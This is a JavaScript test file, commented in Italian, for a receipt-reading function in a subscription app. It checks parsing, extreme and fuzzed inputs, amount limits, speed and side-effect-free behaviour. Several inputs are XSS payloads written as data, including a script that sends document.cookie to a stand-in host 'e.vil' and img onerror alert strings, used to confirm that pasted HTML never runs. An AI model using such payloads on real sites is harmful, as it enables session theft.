// Prove del lettore di ricevute: leggiRicevuta(testo, oggi) sul file di casi condiviso (test/catalogo/casi-ricevute.json,
// lo stesso che eseguirà la parte iPhone) + robustezza (testo enorme, vuoto, HTML, importi mai fuori limite, nessun effetto collaterale).
// Uso: NODE_PATH=$(npm root -g) timeout 280 node test/catalogo/02-ricevute.js
"use strict";
const fs = require("fs"), path = require("path");
const L = require("../funzionali/lib.js");

const CAMPI = ["nome", "cat", "importo", "valuta", "ciclo", "giorno", "mese", "dalCatalogo", "avvisi"];
const norm = (r) => JSON.stringify({ ...r, avvisi: [...r.avvisi].sort() });

(async () => {
  const casi = JSON.parse(fs.readFileSync(path.join(__dirname, "casi-ricevute.json"), "utf8"));
  const { srv, url } = await L.serve(); const b = await L.launch();
  const p = await L.open(b, url, { seed: L.base(), time: "2026-11-15T10:00:00+01:00" });
  const ev = (f, a) => p.evaluate(f, a);

  // =================================================================== A. il file di casi
  const lingue = (l) => casi.filter((c) => c.lingua === l).length;
  L.check("almeno 60 casi in it/de/en/fr + almeno 6 in es", casi.filter((c) => ["it", "de", "en", "fr"].includes(c.lingua)).length >= 60 && lingue("es") >= 6, casi.length);
  L.check("ogni lingua principale ha almeno 8 casi", ["it", "de", "en", "fr"].every((l) => lingue(l) >= 8), ["it", "de", "en", "fr", "es"].map(lingue));
  L.check("id unici e campi presenti in ogni caso", new Set(casi.map((c) => c.id)).size === casi.length && casi.every((c) => typeof c.id === "string" && typeof c.testo === "string" && /^\d{4}-\d{2}-\d{2}$/.test(c.oggi) && CAMPI.every((k) => k in c.atteso)));
  L.check("nel file ci sono: testo vuoto, solo spazi, euro, senza importo, > 100000, due importi, ciclo trimestrale/semestrale/annuale",
    ["it-testo-vuoto", "it-solo-spazi", "it-euro-dazn", "it-senza-importo", "it-importo-enorme", "it-disney-due-importi"].every((id) => casi.some((c) => c.id === id))
    && [3, 6, 12].every((n) => casi.some((c) => c.atteso.ciclo === n)));
  L.check("avvisi del file: solo codici stabili", casi.every((c) => c.atteso.avvisi.every((a) => /^(valuta:[A-Z]{3}|ciclo-assunto|importo-assente|importi-multipli|nome-assente|giorno-assente)$/.test(a))));

  // =================================================================== B. ogni caso
  const out = await ev((cs) => cs.map((c) => leggiRicevuta(c.testo, new Date(c.oggi))), casi);
  let sbagliati = 0;
  casi.forEach((c, i) => {
    const ok = norm(out[i]) === norm(c.atteso);
    if (!ok) sbagliati++;
    L.check(`caso ${c.id} (${c.lingua})`, ok, `atteso ${norm(c.atteso)}, ottenuto ${norm(out[i])}`);
  });
  L.check("tutti i casi del file coincidono", sbagliati === 0, sbagliati);

  // =================================================================== C. forma del risultato
  const forma = (r) => r && Object.keys(r).join() === CAMPI.join() && typeof r.nome === "string" && typeof r.cat === "string"
    && (r.importo === null || (typeof r.importo === "number" && isFinite(r.importo) && r.importo > 0)) && (r.valuta === null || typeof r.valuta === "string")
    && [1, 3, 6, 12].includes(r.ciclo) && (r.giorno === null || (Number.isInteger(r.giorno) && r.giorno >= 1 && r.giorno <= 31))
    && (r.mese === null || (Number.isInteger(r.mese) && r.mese >= 1 && r.mese <= 12)) && typeof r.dalCatalogo === "boolean" && Array.isArray(r.avvisi) && r.avvisi.every((a) => typeof a === "string");
  L.check("forma identica su tutti i casi (stessi campi, stesso ordine, tipi giusti)", out.every(forma), out.findIndex((r) => !forma(r)));
  L.check("cat è sempre un tipo valido (chiave di CATS)", await ev((cs) => cs.every((c) => leggiRicevuta(c.testo, new Date(c.oggi)).cat in CATS), casi));
  L.check("mese presente solo se c'è il giorno; valuta null se manca l'importo; avviso valuta:X solo con valuta non CHF",
    out.every((r) => (r.mese === null || r.giorno !== null) && (r.importo !== null || r.valuta === null) && r.avvisi.filter((a) => a.startsWith("valuta:")).length === (r.valuta && r.valuta !== "CHF" ? 1 : 0)));
  L.check("avvisi coerenti con i campi (importo-assente, nome-assente, giorno-assente)", out.every((r) => r.avvisi.includes("importo-assente") === (r.importo === null) && r.avvisi.includes("nome-assente") === (r.nome === "") && r.avvisi.includes("giorno-assente") === (r.giorno === null)));
  L.check("dalCatalogo=true solo con un nome del CATALOGO", await ev((cs) => cs.every((c) => { const r = leggiRicevuta(c.testo, new Date(c.oggi)); return !r.dalCatalogo || CATALOGO.some((v) => v.nome === r.nome && v.cat === r.cat); }), casi));
  L.check("avvisi senza doppioni", out.every((r) => new Set(r.avvisi).size === r.avvisi.length));

  // ciclo assunto e voce di catalogo annuale: vale il catalogo solo se nel testo non c'e' nessuna parola di ciclo
  const cicli = await ev((ts) => ts.map((t) => { const r = leggiRicevuta(t, new Date(2026, 10, 15)); return [r.ciclo, r.avvisi.includes("ciclo-assunto"), r.avvisi.includes("importi-multipli")]; }),
    ["Mezza tariffa FFS CHF 190.- al mese", "Microsoft 365 Family\nTotale CHF 99.00\nIVA 8.1% CHF 7.42", "Abbonamento generale FFS\nTotale CHF 3995\noppure CHF 340 al mese", "Spotify CHF 12.95"]);
  L.eq("catalogo annuale: con una parola di ciclo vince il testo", cicli[0], [1, false, false]);
  L.eq("catalogo annuale, piu' importi senza parole di ciclo: ciclo del catalogo, senza 'ciclo-assunto'", cicli[1], [12, false, true]);
  L.eq("catalogo annuale, piu' importi con la parola di ciclo di un altro importo: resta prudente (Mese e 'ciclo-assunto')", cicli[2], [1, true, true]);
  L.eq("catalogo mensile senza parole di ciclo: come prima (Mese e 'ciclo-assunto')", cicli[3], [1, true, false]);

  // =================================================================== D. ingressi estremi
  const t = await ev(() => {
    const forme = (r) => Object.keys(r).join();
    const riferimento = forme(leggiRicevuta("", new Date()));
    const res = {};
    const prova = (nome, f) => { try { const r = f(); res[nome] = { ok: forme(r) === riferimento, r }; } catch (e) { res[nome] = { ok: false, errore: String(e) }; } };
    prova("vuoto", () => leggiRicevuta("", new Date(2026, 10, 15)));
    prova("spazi", () => leggiRicevuta("     \n\n\t\t   ", new Date(2026, 10, 15)));
    prova("script", () => leggiRicevuta("<script>document.title='x';fetch('//e.vil/'+document.cookie)</script><img src=x onerror=alert(1)>CHF 9.90 al mese", new Date(2026, 10, 15)));
    prova("null", () => leggiRicevuta(null, new Date(2026, 10, 15)));
    prova("undefined", () => leggiRicevuta(undefined, undefined));
    prova("numero", () => leggiRicevuta(12345, new Date(2026, 10, 15)));
    prova("oggi-non-valido", () => leggiRicevuta("Netflix CHF 17.90 al mese", new Date("non una data")));
    prova("solo-emoji", () => leggiRicevuta("🎬🎬🎬 💸 🧾", new Date(2026, 10, 15)));
    prova("rtl", () => leggiRicevuta("‮elbat CHF 9.90‬ ‏שלום‏ مرحبا", new Date(2026, 10, 15)));
    prova("a-capo-windows", () => leggiRicevuta("Netflix\r\nCHF 19.90\r\n19.11.2026\r\n", new Date(2026, 10, 15)));
    prova("lone-surrogate", () => leggiRicevuta("\ud83d CHF 9.90 \ude00", new Date(2026, 10, 15)));
    prova("controllo", () => leggiRicevuta("Netflix\u0000\u0001\u0007 CHF 9.90​‏", new Date(2026, 10, 15)));
    return res;
  });
  for (const [k, v] of Object.entries(t)) L.check(`ingresso estremo '${k}': nessuna eccezione e forma identica`, v.ok, v.errore || v.r);
  L.eq("vuoto/spazi: tutto vuoto", [t.vuoto.r.nome, t.vuoto.r.importo, t.spazi.r.importo, t.spazi.r.nome], ["", null, null, ""]);
  L.eq("null/undefined/numero = testo vuoto", [t.null.r.importo, t.undefined.r.nome, t.numero.r.nome], [null, "", ""]);
  L.eq("'<script>…</script> CHF 9.90 al mese': importo letto, nome senza HTML", [t.script.r.importo, /[<>]/.test(t.script.r.nome)], [9.9, false]);
  L.eq("controllo/RTL: i caratteri invisibili non sporcano nome e importo", [t.controllo.r.nome, t.controllo.r.importo, t.rtl.r.importo], ["Netflix", 9.9, 9.9]);
  L.eq("oggi non valido: il risultato non cambia", [t["oggi-non-valido"].r.nome, t["oggi-non-valido"].r.importo], ["Netflix", 17.9]);
  L.check("nel nome non finiscono mai '<' o '>' né a capo, nemmeno con HTML nella prima riga o in 'Da:'", await ev(() => {
    const ts = ["<b>Evil</b>\nCHF 5.00", "Da: <script>alert(1)</script> <a@b.ch>\nCHF 5", "From: \"<img src=x onerror=alert(1)>\" <x@y.z>\nCHF 5", "Von: A<b>B\nCHF 5"];
    return ts.every((x) => { const n = leggiRicevuta(x, new Date()).nome; return !/[<>\n\r]/.test(n) && n.length <= 60; });
  }));

  // =================================================================== E. importo mai fuori limite
  const fuori = await ev(() => {
    const max = MAX_AMOUNT, errori = [];
    const sospetti = ["CHF 100000", "CHF 100000.00", "CHF 100000.01", "CHF 100001", "CHF 999999999", "CHF 1'000'000", "EUR 1.000.000,00", "CHF 99999999999999999999999", "CHF 1e9", "Fr. 5.-", "CHF -5", "-CHF 5.00", "CHF 0", "CHF 0.00", "CHF 00.01", "CHF ٢٢٫٩٥", "CHF Infinity", "CHF NaN", "CHF 5,", "CHF .", "CHF 1.2.3.4", "CHF 12345678901234567890.12"];
    for (const s of sospetti) {
      const r = leggiRicevuta(s, new Date());
      if (r.importo !== null && !(typeof r.importo === "number" && isFinite(r.importo) && r.importo > 0 && r.importo <= max)) errori.push([s, r.importo]);
    }
    return { errori, maxOk: leggiRicevuta("CHF 100000", new Date()).importo, over: leggiRicevuta("CHF 100000.01", new Date()), neg: leggiRicevuta("CHF -5", new Date()).importo, zero: leggiRicevuta("CHF 0.00", new Date()).importo };
  });
  L.check("importo sempre null oppure finito, > 0 e <= MAX_AMOUNT (importi enormi, negativi, strani)", fuori.errori.length === 0, fuori.errori);
  L.eq("CHF 100000 = massimo accettato", fuori.maxOk, 100000);
  L.eq("CHF 100000.01: importo null + importo-assente, nessun altro importo inventato", [fuori.over.importo, fuori.over.valuta, fuori.over.avvisi.includes("importo-assente")], [null, null, true]);
  L.eq("importo negativo o zero: null", [fuori.neg, fuori.zero], [null, null]);

  // =================================================================== F. fuzz: mai eccezioni, forma e limiti sempre rispettati
  const fz = await ev(() => {
    let seme = 12345; const rnd = () => (seme = (seme * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
    const pezzi = ["CHF", "Fr.", "SFr.", "€", "EUR", "$", "USD", "-", "−", ".", ",", "'", "’", "/", ":", "%", " ", "  ", "\n", "\r\n", "\t", "0", "1", "5", "19", "31", "2026", "100000", "1.200", "1'234.50", "5,75", "19.11.2026", "2026-11-19", "19/11/2026", "Nov 19", "19 novembre", "19. November", "Netflix", "Spotify", "Max", "TIM", "Salt", "Da:", "From:", "Von:", "De:", "<script>", "</b>", "al mese", "per year", "pro Jahr", "par an", "trimestrale", "3 mesi", "6 mesi", "Total", "Totale", "Betrag", "Importe", "🎬", "ä", "ß", "é", "‮", "\u0000", "Fr", "fr", "CHF-5", "5.-", "..", ",,", "e9", "NaN", "Infinity"];
    const forme = Object.keys(leggiRicevuta("", new Date())).join();
    let n = 0; const errori = [];
    for (let i = 0; i < 400; i++) {
      let s = ""; const len = 1 + Math.floor(rnd() * 40);
      for (let k = 0; k < len; k++) s += pezzi[Math.floor(rnd() * pezzi.length)] + (rnd() < 0.5 ? " " : "");
      try {
        const r = leggiRicevuta(s, new Date(2026, 10, 15)); n++;
        const ok = Object.keys(r).join() === forme && (r.importo === null || (isFinite(r.importo) && r.importo > 0 && r.importo <= MAX_AMOUNT)) && [1, 3, 6, 12].includes(r.ciclo)
          && (r.giorno === null || (r.giorno >= 1 && r.giorno <= 31)) && (r.mese === null || (r.mese >= 1 && r.mese <= 12)) && !/[<>\n\r]/.test(r.nome) && (r.importo !== null || r.valuta === null);
        if (!ok) errori.push([s, r]);
      } catch (e) { errori.push([s, String(e)]); }
    }
    return { n, errori: errori.slice(0, 3) };
  });
  L.check("fuzz: 400 testi casuali, nessuna eccezione, forma e limiti sempre giusti", fz.n === 400 && fz.errori.length === 0, fz.errori);

  // =================================================================== G. velocità: 100 000 caratteri < 500 ms
  const vel = await ev(() => {
    const ora = () => performance.now(), res = {};
    const gen = {
      ricevuta: "Netflix Standard CHF 19.90 al mese, addebito il 19.11.2026. Totale CHF 19.90 IBAN CH93 0076 2011 6238 5295 7\n",
      cifre: "1234567890", punti: "1.1.1.1.1.", importi: "CHF 12.50 ", a: "a", a_capo: "\n", spazi: " ", date: "19.11.2026 ", mesi: "Nov 19 ", chf: "CHF ", virgole: "1,2,3,4,5,", sep: "1 234 567 ", html: "<script>alert(1)</script> ", marcatori: "Da: Max <a@b.c>\n", fr: "Fr. ", lunga_parola: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", da_lungo: "Da: " + "a".repeat(5000), da_chiocciole: "Da: " + "a@".repeat(5000), mesi_numeri: "Nov 1", totali: "Total CHF 5 ", trattini: "-", cifre_e_lettere: "12ab34cd", unicode: "Zürich ✓ مرحبا ",
    };
    for (const [k, base] of Object.entries(gen)) {
      const s = base.repeat(Math.ceil(100000 / base.length)).slice(0, 100000);
      const t0 = ora(); leggiRicevuta(s, new Date(2026, 10, 15)); res[k] = Math.round(ora() - t0);
    }
    const un = "x".repeat(99990) + "CHF 9.90"; const t1 = ora(); const r = leggiRicevuta(un, new Date(2026, 10, 15)); res.fondo = Math.round(ora() - t1); res.fondoImporto = r.importo;
    return res;
  });
  const lenti = Object.entries(vel).filter(([k, v]) => k !== "fondoImporto" && v >= 500);
  L.check("100 000 caratteri di 24 tipi di testo diversi: ognuno < 500 ms", lenti.length === 0, lenti);
  console.log("      tempi (ms): " + Object.entries(vel).filter(([k]) => k !== "fondoImporto").map(([k, v]) => k + "=" + v).join(" "));
  L.eq("oltre il limite di lettura (testo troncato) non crolla: nessun errore, nessun importo inventato", vel.fondoImporto, null);

  // =================================================================== H. funzione pura
  const puro = await ev(async () => {
    const prima = { s: JSON.stringify(S), cat: JSON.stringify(CATALOGO), ls: JSON.stringify(Object.assign({}, localStorage)), ss: JSON.stringify(Object.assign({}, sessionStorage)), dom: document.body.innerHTML.length, titolo: document.title };
    let rete = 0; const f0 = window.fetch, x0 = XMLHttpRequest.prototype.open, b0 = navigator.sendBeacon;
    window.fetch = (...a) => { rete++; return f0(...a); }; XMLHttpRequest.prototype.open = function (...a) { rete++; return x0.apply(this, a); }; navigator.sendBeacon = (...a) => { rete++; return b0 ? b0.apply(navigator, a) : false; };
    const consola = []; const l0 = console.log, e0 = console.error, w0 = console.warn; console.log = console.error = console.warn = (...a) => consola.push(a);
    const t = "<script>window.__x=1</script>\nNetflix CHF 19.90 al mese 19.11.2026"; const r1 = leggiRicevuta(t, new Date()), r2 = leggiRicevuta(t, new Date());
    console.log = l0; console.error = e0; console.warn = w0; window.fetch = f0; XMLHttpRequest.prototype.open = x0; navigator.sendBeacon = b0;
    const dopo = { s: JSON.stringify(S), cat: JSON.stringify(CATALOGO), ls: JSON.stringify(Object.assign({}, localStorage)), ss: JSON.stringify(Object.assign({}, sessionStorage)), dom: document.body.innerHTML.length, titolo: document.title };
    r1.avvisi.push("x"); const r3 = leggiRicevuta(t, new Date());
    return { uguale: JSON.stringify(prima) === JSON.stringify(dopo), rete, consola: consola.length, stessoRisultato: JSON.stringify(r2) === JSON.stringify(leggiRicevuta(t, new Date())), indipendente: r3.avvisi.length === r2.avvisi.length, scriptEseguito: window.__x };
  });
  L.check("pura: dati dell'app (S), CATALOGO, localStorage, sessionStorage, DOM e titolo invariati", puro.uguale);
  L.eq("pura: nessuna richiesta di rete, nessun log in console", [puro.rete, puro.consola], [0, 0]);
  L.check("pura: stesso testo = stesso risultato; i risultati non condividono oggetti (avvisi indipendenti)", puro.stessoRisultato && puro.indipendente);
  L.check("nessun HTML interpretato: lo <script> incollato non gira", puro.scriptEseguito === undefined);
  L.check("il testo incollato non viene salvato: nessuna chiave nuova in localStorage/sessionStorage", await ev(() => { const k0 = Object.keys(localStorage).join() + "|" + Object.keys(sessionStorage).join(); leggiRicevuta("Spotify CHF 22.95 SEGRETO-12345", new Date()); return k0 === Object.keys(localStorage).join() + "|" + Object.keys(sessionStorage).join() && !JSON.stringify(Object.assign({}, localStorage)).includes("SEGRETO-12345"); }));

  // =================================================================== I. il resto dell'app non cambia
  L.eq("rawAmount/parseAmount invariati ('1.200'=1200, '5,75', \"1'234.50\", 'CHF 5,75', tetto 100000)", await ev(() => [parseAmount("1.200"), parseAmount("5,75"), parseAmount("1'234.50"), parseAmount("CHF 5,75"), parseAmount("999999"), parseAmount("1.234,50"), parseAmount("abc")]), [1200, 5.75, 1234.5, 5.75, 100000, 1234.5, 0]);
  L.eq("trovaNelCatalogo: senza contesto come prima ('Max' c'è, 'maximum' no)", await ev(() => [(trovaNelCatalogo("abbonamento Max") || {}).nome, trovaNelCatalogo("maximum 5")]), ["Max", null]);
  L.eq("trovaNelCatalogo con contesto: una voce debole serve il contesto", await ev(() => [trovaNelCatalogo("Il tuo abbonamento max scade", "Buongiorno"), (trovaNelCatalogo("Il tuo abbonamento max scade", "Max") || {}).nome]), [null, "Max"]);
  L.check("nessun errore JS", p.errors.length === 0, p.errors);
  await p.ctx.close();

  await b.close(); srv.close(); L.summary("ricevute: lettore e casi condivisi");
})().catch((e) => { console.log("FAIL  eccezione test: " + e.message + "\n" + e.stack.split("\n").slice(0, 5).join("\n")); process.exit(1); });
